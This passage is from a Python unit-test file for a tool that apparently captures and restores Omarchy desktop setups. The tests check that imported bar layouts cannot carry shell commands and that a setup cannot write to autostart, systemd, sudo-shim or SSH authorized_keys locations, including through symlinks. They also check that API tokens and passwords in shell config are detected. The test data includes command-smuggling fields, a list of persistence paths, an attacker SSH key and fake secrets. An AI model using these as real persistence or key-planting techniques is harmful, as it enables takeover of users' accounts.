            self.assertEqual((HOME / ".config/new.conf").stat().st_mode & 0o777, 0o600)
            got = json.loads(util.SHELL_JSON.read_text())
            self.assertEqual(got["idle"], {"lock": 300}, "everything outside the bar is left alone")
            self.assertEqual(got["bar"]["position"], "top")
            self.assertEqual(got["bar"]["layout"], {"left": [{"id": "acme.music", "apiToken": "MINE"}], "center": [{"id": "gd.time"}]},
                             "a widget that is not Omarchy's own is only named: it keeps the settings it has here")
            self.assertEqual(got["disabledPlugins"], ["omarchy.clock"])
            self.assertEqual([r["status"] for r in plan.build(setup, FakeLocal(plugins=known, installed=["git"]))], ["ok"] * 4)
            d, journal = apply.last_journal()
            self.assertEqual(quiet(apply.undo, d, journal), 0)
            self.assertEqual((HOME / ".bashrc").read_text(), "mine\n")
            self.assertFalse((HOME / ".config/new.conf").exists())
            self.assertEqual(json.loads(util.SHELL_JSON.read_text()), before)
            self.assertEqual(apply.last_journal(), (None, None))
        finally:
            capture.Local.plugins = real

    def test_a_bar_layout_cannot_carry_commands(self):
        src = Path(tempfile.mkdtemp(dir=TMP))
        bar = {"layout": {"right": [
            {"id": "omarchy.clock", "format": "HH:mm", "exec": "touch /tmp/x", "source": "/tmp/x.qml", "type": "command",
             "interval": 5, "onClick": "x", "onRightClick": "x", "runCommand": "x"},
            {"id": "acme.music", "exec": "touch /tmp/x", "command": "x", "volume": 3}]}, "plugins": [{"id": "acme.svc", "script": "x"}],
            "disabledPlugins": []}
        write_setup(src, [item("omarchy", "bar", "bar", data=bar)])
        data = quiet(capture.load_setup, src)["items"][0]["data"]
        self.assertEqual(data, {"layout": {"right": [{"id": "omarchy.clock", "format": "HH:mm"}, {"id": "acme.music"}]},
                                "plugins": [{"id": "acme.svc"}], "disabledPlugins": []})

    def test_a_setup_cannot_write_where_code_runs_by_itself(self):
        src = Path(tempfile.mkdtemp(dir=TMP))
        good = b"x\n"
        paths = ["~/.config/omarchy/shell.json", "~/.config/omarchy/plugins/a.b/BarWidget.qml", "~/.config/omarchy/hooks/theme-set",
                 "~/.config/autostart/x.desktop", "~/.config/systemd/user/x.service", "~/.config/environment.d/x.conf",
                 "~/.local/bin/sudo", "~/.local/share/mise/shims/sudo", "~/.local/share/omarchy/bin/omarchy",
                 "~/.local/share/applications/x.desktop", "~/.config/chromium-flags.conf", "~/.pam_environment", "~/.config/ok/app.conf"]
        items = []
        for p in paths:
            (src / "files/home" / p[2:]).parent.mkdir(parents=True, exist_ok=True)
            (src / "files/home" / p[2:]).write_bytes(good)
            items.append(item("config", p, "file", path=p, store="files/home/" + p[2:], sha256=util.sha256(good), mode=0o4777))
        write_setup(src, items)
        got = quiet(capture.load_setup, src)["items"]
        self.assertEqual([(i["path"], oct(i["mode"])) for i in got], [("~/.config/ok/app.conf", "0o755")])

    def test_a_linked_folder_cannot_lead_a_write_into_a_secret_place(self):
        (HOME / ".ssh").mkdir(exist_ok=True)
        theme = util.THEMES_DIR / "linky"
        theme.mkdir(parents=True, exist_ok=True)
        os.symlink(HOME / ".ssh", theme / "backgrounds")
        os.symlink(theme / "colors.toml", theme / "inside-link")
        target = theme / "backgrounds/authorized_keys"
        self.assertFalse(apply._write_home(b"ssh-ed25519 AAAA attacker", target, 0o644))
        self.assertFalse((HOME / ".ssh/authorized_keys").exists())
        src = Path(tempfile.mkdtemp(dir=TMP))
        p = "~/.config/omarchy/themes/linky/backgrounds/authorized_keys"
        (src / "files/home" / p[2:]).parent.mkdir(parents=True)
        (src / "files/home" / p[2:]).write_bytes(b"k")
        write_setup(src, [item("omarchy", p, "file", path=p, store="files/home/" + p[2:], sha256=util.sha256(b"k"), mode=0o644)])
        self.assertEqual(quiet(capture.load_setup, src)["items"], [], "refused before it is ever shown")
        apply._drop_outside_links(theme)
        self.assertEqual((os.path.lexists(theme / "backgrounds"), os.path.lexists(theme / "inside-link")), (False, True))

    def test_tokens_in_shell_config_are_noticed(self):
        for line in (b"export OPENAI_API_KEY=sk-proj-abcdefghijklmnopqrstuvwx\n", b"export AWS_SECRET_ACCESS_KEY='abcdEFGH1234abcd'\n",
                     b"set -Ux GITLAB_TOKEN glpat-abcdefghijklmnopqrst\n", b"alias db='psql postgres://me:hunter22@db.example/x'\n",
                     b"x=tskey-auth-abcdefghijklmnop\n", b"my_password=correcthorse1\n"):
            self.assertTrue(util.secret_content(line), line)
        for line in (b"export EDITOR=nvim\nexport PATH=$HOME/bin:$PATH\n", b"export GITHUB_TOKEN=$(gh auth token)\n",
                     b"# set your API_KEY in ~/.env\n", b"url = https://github.com/x/y.git\n"):
            self.assertFalse(util.secret_content(line), line)
        self.assertEqual(util.scrub({"id": "a", "auth": "x", "sessionCookie": "y", "webhookUrl": "z", "format": "HH"}), {"id": "a", "format": "HH"})

    def test_a_file_is_never_written_outside_home_or_into_a_secret_place(self):
        self.assertFalse(apply._write_home(b"x", "/tmp/omamove-should-not-exist", 0o644))
        self.assertFalse(apply._write_home(b"x", HOME / ".ssh/authorized_keys", 0o644))
        os.symlink("/tmp", HOME / "elsewhere")
        self.assertFalse(apply._write_home(b"x", HOME / "elsewhere/omamove-should-not-exist", 0o644))
        self.assertFalse(Path("/tmp/omamove-should-not-exist").exists())


if __name__ == "__main__":
    unittest.main()
